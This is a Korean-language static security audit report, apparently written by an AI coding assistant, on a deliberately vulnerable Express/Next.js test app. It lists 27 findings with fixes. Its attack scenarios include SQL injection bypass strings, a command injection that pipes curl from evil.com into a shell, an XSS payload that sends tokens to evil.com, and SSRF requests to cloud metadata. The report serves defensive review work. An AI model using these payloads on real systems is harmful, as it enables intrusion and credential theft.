# Security Vulnerability Analysis Report

**Project:** `claude-code-security-review-test`
**Date:** 2026-02-25
**Analyzer:** Claude Code (claude-sonnet-4-6)
**Scope:** Full source code — backend (Express/TypeScript) + frontend (Next.js/React)

---

## Executive Summary

총 **27개의 보안 취약점**이 발견되었습니다.

| Severity | Count |
|----------|-------|
| Critical | 5 |
| High | 11 |
| Medium | 9 |
| Low | 2 |

이 프로젝트는 OWASP Top 10의 거의 모든 카테고리에 걸쳐 심각한 취약점을 포함하고 있습니다. 특히 SQL Injection, Command Injection, Path Traversal, Mass Assignment(권한 상승), 비밀번호 평문 저장은 즉각적인 수정이 필요합니다.

---

## Vulnerability Summary Table

| # | Severity | OWASP | Vulnerability | File |
|---|----------|-------|---------------|------|
| 1 | **Critical** | A03 Injection | SQL Injection — Login | `backend/src/routes/auth.ts:55` |
| 2 | **Critical** | A03 Injection | Second-order SQL Injection | `backend/src/routes/posts.ts:46-51` |
| 3 | **Critical** | A03 Injection | Command Injection | `backend/src/routes/files.ts:66` |
| 4 | **Critical** | A01 Access Control | Path Traversal (File Download) | `backend/src/routes/files.ts:50` |
| 5 | **Critical** | A07 Auth Failures | Mass Assignment — Privilege Escalation | `backend/src/routes/auth.ts:32-33` |
| 6 | High | A02 Cryptographic | Plaintext Password Storage | `backend/src/database.ts:56-58` |
| 7 | High | A02 Cryptographic | Hardcoded JWT Secret | `backend/src/middleware/auth.ts:5` |
| 8 | High | A05 Misconfiguration | CORS Wildcard with Credentials | `backend/src/server.ts:13-16` |
| 9 | High | A01 Access Control | Unauthenticated User Dump (with passwords) | `backend/src/routes/auth.ts:87-90` |
| 10 | High | A01 Access Control | IDOR — Private Post Access | `backend/src/routes/posts.ts:56-63` |
| 11 | High | A01 Access Control | IDOR — Unauthorised Post Delete/Update | `backend/src/routes/posts.ts:82-95` |
| 12 | High | A10 SSRF | Server-Side Request Forgery | `backend/src/routes/links.ts:23-26` |
| 13 | High | A03 Injection | Stored XSS — Post Content | `backend/src/routes/posts.ts:66-79` |
| 14 | High | A05 Misconfiguration | Missing Security Headers | `backend/src/server.ts` |
| 15 | High | A04 Insecure Design | Unrestricted File Upload | `backend/src/routes/files.ts:16-24` |
| 16 | High | A07 Auth Failures | JWT No Expiry | `backend/src/routes/auth.ts:64-67` |
| 17 | Medium | A07 Auth Failures | JWT Algorithm Not Restricted | `backend/src/middleware/auth.ts:16` |
| 18 | Medium | A05 Misconfiguration | SQL Query Leaked in Error Response | `backend/src/routes/auth.ts:74` |
| 19 | Medium | A05 Misconfiguration | Stack Trace Exposed in Error Handler | `backend/src/server.ts:35-38` |
| 20 | Medium | A07 Auth Failures | JWT Stored in localStorage | `frontend/src/app/login/page.tsx:26-27` |
| 21 | Medium | A01 Access Control | Open Redirect After Login | `frontend/src/app/login/page.tsx:29-31` |
| 22 | Medium | A04 Insecure Design | ReDoS — Catastrophic Regex | `backend/src/routes/auth.ts:10` |
| 23 | Medium | A05 Misconfiguration | Absolute Server Path in Upload Response | `backend/src/routes/files.ts:39` |
| 24 | Medium | A07 Auth Failures | No Rate Limiting | `backend/src/server.ts` |
| 25 | Medium | A05 Misconfiguration | Wildcard Image Hostname in Next.js | `frontend/next.config.ts:8` |
| 26 | Low | A02 Cryptographic | Hardcoded Credentials in Seed Data | `backend/src/database.ts:64` |
| 27 | Low | A01 Access Control | Admin Link Visible to All Users | `frontend/src/app/layout.tsx:36` |

---

## Critical Findings

---

### VULN-01 — SQL Injection (Login)

**File:** `backend/src/routes/auth.ts:55`
**OWASP:** A03:2021 Injection | **Severity:** Critical

**취약한 코드:**
```typescript
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
const user = db.prepare(query).get() as User | undefined;
```

**공격 시나리오:**
```
username: ' OR '1'='1'--
password: anything
→ 실행 SQL: SELECT * FROM users WHERE username = '' OR '1'='1'--' AND password = '...'
→ 첫 번째 사용자(admin)로 로그인 성공 — 인증 완전 우회
```

**수정 방법:** 파라미터화된 쿼리 사용
```typescript
const user = db.prepare(
  "SELECT * FROM users WHERE username = ? AND password = ?"
).get(username, passwordHash) as User | undefined;
```

---

### VULN-02 — Second-order SQL Injection

**File:** `backend/src/routes/posts.ts:46-51`
**OWASP:** A03:2021 Injection | **Severity:** Critical

**취약한 코드:**
```typescript
const username = req.user!.username;  // JWT에서 가져온 값

const posts = db.prepare(
  `SELECT p.* FROM posts p
   INNER JOIN users u ON p.user_id = u.id
   WHERE u.username = '${username}'  // 직접 문자열 삽입!
   ORDER BY p.created_at DESC`
).all();
```

**공격 시나리오:**
```
1. 회원가입: username = "x' OR '1'='1'--"
2. 로그인 → JWT에 악성 username 저장
3. GET /api/posts/mine → 모든 게시글(비공개 포함) 반환
```

**수정 방법:**
```typescript
const posts = db.prepare(
  "SELECT p.* FROM posts p INNER JOIN users u ON p.user_id = u.id WHERE u.username = ? ORDER BY p.created_at DESC"
).all(username) as Post[];
```

---

### VULN-03 — Command Injection

**File:** `backend/src/routes/files.ts:66`
**OWASP:** A03:2021 Injection | **Severity:** Critical

**취약한 코드:**
```typescript
exec(`file uploads/${name}`, (err, stdout, stderr) => {
  // name은 req.query.name — 검증 없음
```

**공격 시나리오:**
```
GET /api/files/info?name=foo;curl+https://evil.com/shell.sh|sh
→ 서버에서 임의 OS 명령 실행
```

**수정 방법:** `execFile`로 교체하고 파일명 검증
```typescript
import { execFile } from "child_process";
// 파일명에서 영숫자+확장자만 허용
const safeName = path.basename(name).replace(/[^a-zA-Z0-9._-]/g, '');
execFile("file", [path.join(UPLOADS_DIR, safeName)], callback);
```

---

### VULN-04 — Path Traversal (File Download)

**File:** `backend/src/routes/files.ts:43-57`
**OWASP:** A01:2021 Broken Access Control | **Severity:** Critical

**취약한 코드:**
```typescript
const filePath = path.join(UPLOADS_DIR, name);  // ../ 시퀀스 미검증

if (!fs.existsSync(filePath)) {
  return res.status(404).json({ error: "File not found" });
}
return res.download(filePath);  // 서버 내 임의 파일 다운로드 가능
```

**공격 시나리오:**
```
GET /api/files/download?name=../../src/database.ts  → 소스코드 유출
GET /api/files/download?name=../../data/app.db      → 전체 SQLite DB 다운로드
```

**수정 방법:**
```typescript
const filePath = path.resolve(UPLOADS_DIR, name);
if (!filePath.startsWith(UPLOADS_DIR + path.sep)) {
  return res.status(400).json({ error: "Invalid filename" });
}
```

---

### VULN-05 — Mass Assignment / Privilege Escalation

**File:** `backend/src/routes/auth.ts:32-33`
**OWASP:** A01:2021 Broken Access Control | **Severity:** Critical

**취약한 코드:**
```typescript
const defaults = { role: "user" };
const userData = { ...defaults, ...req.body };  // req.body가 나중에 spread → role 덮어씀

db.prepare(
  "INSERT INTO users (username, password, email, role) VALUES (@username, @password, @email, @role)"
).run(userData);
```

**공격 시나리오:**
```bash
curl -X POST http://localhost:4000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker","password":"pw","email":"h@h.com","role":"admin"}'
# → admin 권한 계정 생성 성공
```

**수정 방법:** req.body를 통째로 spread하지 말고 필요한 필드만 추출
```typescript
const { username, password, email } = req.body;
const userData = { username, password, email, role: "user" };
```

---

## High Findings

---

### VULN-06 — Plaintext Password Storage

**Files:** `backend/src/database.ts:56-58`, `backend/src/routes/auth.ts:36-40`
**OWASP:** A02:2021 Cryptographic Failures | **Severity:** High

비밀번호가 해싱 없이 평문으로 저장됩니다. SQLi, IDOR, Path Traversal 등 단 하나의 취약점만 악용해도 모든 사용자의 비밀번호가 즉시 노출됩니다.

**수정 방법:** bcrypt 적용 (cost factor ≥ 12)
```typescript
import bcrypt from "bcrypt";
const hash = await bcrypt.hash(password, 12);
```

---

### VULN-07 — Hardcoded JWT Secret

**File:** `backend/src/middleware/auth.ts:5`
**OWASP:** A02:2021 Cryptographic Failures | **Severity:** High

```typescript
export const JWT_SECRET = process.env.JWT_SECRET || "secret123";
```

환경변수 미설정 시 `"secret123"`을 사용합니다. 공개 레포지토리에 노출되어 있어 누구든 임의 토큰을 위조할 수 있습니다.

**수정 방법:** 환경변수 미설정 시 서버 시작 거부
```typescript
const JWT_SECRET = process.env.JWT_SECRET;
if (!JWT_SECRET) throw new Error("JWT_SECRET environment variable is required");
```

---

### VULN-08 — CORS Wildcard with Credentials

**File:** `backend/src/server.ts:13-16`
**OWASP:** A05:2021 Security Misconfiguration | **Severity:** High

```typescript
cors({ origin: "*", credentials: true })
```

Origin 제한 없이 모든 도메인에서의 요청을 허용합니다.

**수정 방법:** 특정 도메인만 허용
```typescript
cors({ origin: "https://yourdomain.com", credentials: true })
```

---

### VULN-09 — Unauthenticated User Dump (With Passwords)

**File:** `backend/src/routes/auth.ts:87-90`
**OWASP:** A01:2021 Broken Access Control | **Severity:** High

```typescript
router.get("/users", (_req: Request, res: Response) => {
  const users = db.prepare("SELECT * FROM users").all();  // 인증 없음, password 포함
  return res.json(users);
});
```

누구나 `GET /api/auth/users`로 모든 사용자의 평문 비밀번호를 조회할 수 있습니다.

**수정 방법:** 인증 미들웨어 추가 및 password 컬럼 제외
```typescript
router.get("/users", verifyToken, requireAdmin, (_req, res) => {
  const users = db.prepare("SELECT id, username, email, role, created_at FROM users").all();
  return res.json(users);
});
```

---

### VULN-10 — IDOR: Private Post Access

**File:** `backend/src/routes/posts.ts:56-63`
**OWASP:** A01:2021 Broken Access Control | **Severity:** High

```typescript
router.get("/:id", verifyToken, (req: Request, res: Response) => {
  const post = db.prepare("SELECT * FROM posts WHERE id = ?").get(req.params.id);
  return res.json(post);  // is_private / 소유권 확인 없음
});
```

시드 데이터의 비공개 게시글(id=2)에는 실제처럼 보이는 인프라 자격증명이 포함되어 있어 즉시 악용 가능합니다.

**수정 방법:**
```typescript
if (post.is_private && post.user_id !== req.user!.id && req.user!.role !== "admin") {
  return res.status(403).json({ error: "Forbidden" });
}
```

---

### VULN-11 — IDOR: Unauthorised Post Delete/Update

**File:** `backend/src/routes/posts.ts:82-95`
**OWASP:** A01:2021 Broken Access Control | **Severity:** High

인증된 모든 사용자가 다른 사용자의 게시글을 수정하거나 삭제할 수 있습니다.

**수정 방법:** 수정 전 소유권 검증
```typescript
const post = db.prepare("SELECT user_id FROM posts WHERE id = ?").get(req.params.id);
if (!post || (post.user_id !== req.user!.id && req.user!.role !== "admin")) {
  return res.status(403).json({ error: "Forbidden" });
}
```

---

### VULN-12 — Server-Side Request Forgery (SSRF)

**File:** `backend/src/routes/links.ts:23-26`
**OWASP:** A10:2021 SSRF | **Severity:** High

```typescript
const response = await fetch(url, { ... });  // url은 사용자 입력, 검증 없음
```

**공격 시나리오:**
```bash
# 내부 사용자 목록 조회
{"url": "http://localhost:4000/api/auth/users"}

# AWS 메타데이터 → IAM 자격증명 탈취
{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/role-name"}
```

**수정 방법:** 사설 IP 대역 및 localhost 차단
```typescript
function isSafeUrl(raw: string): boolean {
  let parsed: URL;
  try { parsed = new URL(raw); } catch { return false; }
  if (!["http:", "https:"].includes(parsed.protocol)) return false;
  const h = parsed.hostname;
  if (/^(localhost|127\.|10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.|169\.254\.|::1$)/i.test(h)) return false;
  return true;
}
```

---

### VULN-13 — Stored XSS via Post Content

**Files:** `backend/src/routes/posts.ts:66-79`, `frontend/src/app/page.tsx:76`, `frontend/src/app/posts/[id]/page.tsx:41`
**OWASP:** A03:2021 Injection (XSS) | **Severity:** High

백엔드에서 HTML 새니타이징 없이 저장하고, 프론트엔드에서 `dangerouslySetInnerHTML`로 렌더링합니다. 심지어 폼 안내 문구에 "Content (HTML supported)"라고 적혀 있어 적극적으로 HTML 입력을 유도합니다.

**공격 페이로드:**
```html
<script>fetch("https://evil.com/steal?t="+localStorage.getItem("token"))</script>
```

**수정 방법:**
```typescript
// 프론트엔드
import DOMPurify from "dompurify";
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(post.content) }} />
```

---

### VULN-14 — Missing Security Headers

**File:** `backend/src/server.ts`
**OWASP:** A05:2021 Security Misconfiguration | **Severity:** High

`helmet` 미들웨어가 없어 다음 헤더들이 모두 누락되어 있습니다:

| Header | 미설정 시 위험 |
|--------|--------------|
| `Content-Security-Policy` | 외부 스크립트 로드 가능 (XSS) |
| `Strict-Transport-Security` | HTTP 다운그레이드 공격 |
| `X-Frame-Options` | 클릭재킹 |
| `X-Content-Type-Options` | MIME 스니핑 공격 |
| `X-Powered-By` | Express 버전 노출 |

**수정 방법:**
```typescript
import helmet from "helmet";
app.use(helmet());
```

---

### VULN-15 — Unrestricted File Upload

**File:** `backend/src/routes/files.ts:16-24`
**OWASP:** A04:2021 Insecure Design | **Severity:** High

파일 타입, MIME 타입, 확장자, 크기 제한이 전혀 없습니다. `.html` 파일 업로드 후 정적 파일 서빙으로 XSS 실행이 가능합니다.

**수정 방법:** `fileFilter` 추가
```typescript
const upload = multer({
  storage,
  fileFilter: (_req, file, cb) => {
    const allowed = ["image/jpeg", "image/png", "image/gif", "application/pdf"];
    cb(null, allowed.includes(file.mimetype));
  },
  limits: { fileSize: 5 * 1024 * 1024 }  // 5MB
});
```

---

### VULN-16 — JWT Tokens Never Expire

**File:** `backend/src/routes/auth.ts:64-67`
**OWASP:** A07:2021 Authentication Failures | **Severity:** High

```typescript
const token = jwt.sign(
  { id: user.id, username: user.username, role: user.role },
  JWT_SECRET
  // expiresIn 없음 → 영구 유효
);
```

**수정 방법:**
```typescript
const token = jwt.sign({ ... }, JWT_SECRET, { expiresIn: "1h" });
```

---

## Medium Findings

---

### VULN-17 — JWT Algorithm Not Restricted

**File:** `backend/src/middleware/auth.ts:16`
**OWASP:** A07:2021 | **Severity:** Medium

```typescript
// algorithms 옵션 미지정 → 알고리즘 혼동 공격 가능성
const payload = jwt.verify(token, JWT_SECRET) as JwtPayload;
```

**수정 방법:**
```typescript
const payload = jwt.verify(token, JWT_SECRET, { algorithms: ["HS256"] }) as JwtPayload;
```

---

### VULN-18 — SQL Query Leaked in Error Response

**File:** `backend/src/routes/auth.ts:74`
**OWASP:** A05:2021 | **Severity:** Medium

```typescript
} catch (err: any) {
  return res.status(500).json({ error: err.message, debug: { query } });
  // 전체 SQL 쿼리가 클라이언트에 노출
}
```

**수정 방법:** 서버 측 로깅만 수행
```typescript
} catch (err: any) {
  console.error("Login error:", err.message);
  return res.status(500).json({ error: "Internal server error" });
}
```

---

### VULN-19 — Stack Trace Exposed in Error Handler

**File:** `backend/src/server.ts:35-38`
**OWASP:** A05:2021 | **Severity:** Medium

```typescript
app.use((err: Error, _req, res, _next) => {
  res.status(500).json({ error: err.message, stack: err.stack });
  // 전체 스택 트레이스 노출
});
```

**수정 방법:**
```typescript
app.use((err: Error, _req, res, _next) => {
  console.error(err);
  res.status(500).json({ error: "Internal server error" });
});
```

---

### VULN-20 — JWT Stored in localStorage (XSS-Stealable)

**File:** `frontend/src/app/login/page.tsx:26-27`
**OWASP:** A07:2021 | **Severity:** Medium

```typescript
localStorage.setItem("token", data.token);
```

XSS 공격(VULN-13)과 결합하면 토큰 즉시 탈취 가능합니다.

**수정 방법:** `HttpOnly; Secure; SameSite=Strict` 쿠키로 대체

---

### VULN-21 — Open Redirect After Login

**File:** `frontend/src/app/login/page.tsx:29-31`
**OWASP:** A01:2021 | **Severity:** Medium

```typescript
const returnUrl = params.get("returnUrl") || "/";
window.location.href = returnUrl;  // 외부 URL 검증 없음
```

**공격:**
```
https://site.com/login?returnUrl=https://evil.com/phishing
```

**수정 방법:** 상대 경로만 허용
```typescript
const raw = params.get("returnUrl") ?? "/";
const safeUrl = /^\/(?!\/)/.test(raw) ? raw : "/";
window.location.href = safeUrl;
```

---

### VULN-22 — ReDoS (Catastrophic Regex Backtracking)

**File:** `backend/src/routes/auth.ts:10`
**OWASP:** A04:2021 | **Severity:** Medium

```typescript
function isValidUsername(username: string): boolean {
  return /^(\w+\s?)*$/.test(username) && username.length <= 30;
  //      ^^^^^^^^^^^ 중첩 수량자 → 지수적 백트래킹
}
```

Node.js 이벤트 루프를 단일 요청으로 수초간 차단할 수 있습니다.

**수정 방법:**
```typescript
function isValidUsername(username: string): boolean {
  return /^[a-zA-Z0-9_]{3,30}$/.test(username);
}
```

---

### VULN-23 — Absolute Server Path in Upload Response

**File:** `backend/src/routes/files.ts:39`
**OWASP:** A05:2021 | **Severity:** Medium

```typescript
return res.status(201).json({
  path: req.file.path,  // 예: /home/ubuntu/app/uploads/1714000000000-evil.sh
});
```

**수정 방법:** 서버 내부 경로 제거
```typescript
return res.status(201).json({
  filename: req.file.filename,
  url: `/uploads/${req.file.filename}`,
  size: req.file.size,
});
```

---

### VULN-24 — No Rate Limiting

**File:** `backend/src/server.ts`
**OWASP:** A07:2021 | **Severity:** Medium

로그인 엔드포인트에 속도 제한이 없어 무제한 브루트포스 공격이 가능합니다.

**수정 방법:**
```typescript
import rateLimit from "express-rate-limit";
const loginLimiter = rateLimit({ windowMs: 15 * 60 * 1000, max: 20 });
app.use("/api/auth/login", loginLimiter);
```

---

### VULN-25 — Wildcard Image Hostname in Next.js

**File:** `frontend/next.config.ts:8`
**OWASP:** A05:2021 | **Severity:** Medium

```typescript
images: {
  remotePatterns: [{ protocol: "https", hostname: "**" }]  // 모든 도메인 허용
}
```

Next.js 이미지 최적화 프록시가 서버 측 SSRF 벡터로 악용될 수 있습니다.

**수정 방법:** 알려진 도메인만 허용
```typescript
remotePatterns: [
  { protocol: "https", hostname: "images.yourdomain.com" }
]
```

---

## Low Findings

---

### VULN-26 — Hardcoded Credentials in Seed Data

**File:** `backend/src/database.ts:64`
**OWASP:** A02:2021 | **Severity:** Low

```typescript
('Infrastructure Notes', 'DB host: db.internal\nDB pass: Tr0ub4dor&3\nRedis: 10.0.0.5:6379', 1)
```

`is_private = 1`로 설정되어 있지만 VULN-10(IDOR)으로 인해 인증된 모든 사용자가 읽을 수 있습니다. 비공개 플래그는 접근 제어를 대체하지 않습니다.

---

### VULN-27 — Admin Link Visible to All Users

**File:** `frontend/src/app/layout.tsx:36`
**OWASP:** A01:2021 | **Severity:** Low

```tsx
<a href="/admin" style={navLink}>Admin</a>  // 모든 방문자에게 표시
```

인증 상태나 역할과 무관하게 관리자 링크가 노출됩니다.

---

## Dependency Review

| Package | Version | Status |
|---------|---------|--------|
| `express` | 4.22.1 | 알려진 Critical CVE 없음 |
| `jsonwebtoken` | 9.0.3 | `alg:none` 기본 차단됨; `algorithms` 옵션 지정 권장 |
| `multer` | 1.4.5-lts.2 | 파일 타입 검증 미내장 (VULN-15) |
| `better-sqlite3` | 9.6.0 | 알려진 Critical CVE 없음; 파라미터화 쿼리 미활용이 문제 |
| `next` | 14.2.3 | 설정 문제 (VULN-25) |

의존성 자체의 CVE는 없으며, 모든 취약점은 **코드 레벨** 문제입니다.

---

## Prioritised Remediation

### Immediate (즉시 수정 필요)
1. **VULN-01** — SQL Injection (Login) → 파라미터화 쿼리
2. **VULN-03** — Command Injection → `execFile` + 입력 검증
3. **VULN-04** — Path Traversal → `path.resolve` + 경계 검사
4. **VULN-05** — Mass Assignment → `req.body` 필드 선택적 추출
5. **VULN-09** — Unauthenticated User Dump → 인증 미들웨어 추가

### Short-term (스프린트 내)
6. **VULN-02** — Second-order SQL Injection
7. **VULN-06** — Plaintext Passwords → bcrypt
8. **VULN-07** — Hardcoded JWT Secret → 환경변수 강제화
9. **VULN-10/11** — IDOR → 소유권 검증
10. **VULN-12** — SSRF → URL 검증
11. **VULN-13** — Stored XSS → DOMPurify
12. **VULN-14** — Missing Security Headers → helmet
13. **VULN-16** — JWT No Expiry → `expiresIn` 설정

### Medium-term
14. **VULN-15** — File Upload → `fileFilter` + 크기 제한
15. **VULN-17~25** — 나머지 Medium 취약점들

### Housekeeping
16. **VULN-26/27** — Low 취약점들

---

*이 보고서는 정적 코드 분석을 기반으로 작성되었습니다. 동적 테스트를 통한 추가 검증을 권장합니다.*


  ┌──────────────┬──────────────────┐                                                                │     항목     │       수치       │
  ├──────────────┼──────────────────┤                                                              
  │ Total tokens │ 62,052           │
  ├──────────────┼──────────────────┤
  │ Tool uses    │ 30회             │
  ├──────────────┼──────────────────┤
  │ Duration     │ 262초 (약 4.4분) │
  └──────────────┴──────────────────┘

  메인 대화 컨텍스트 + 문서 작성에 사용된 토큰은 별도로, 보안 분석 자체(서브에이전트)에서 62,052   
  토큰이 소요됐습니다.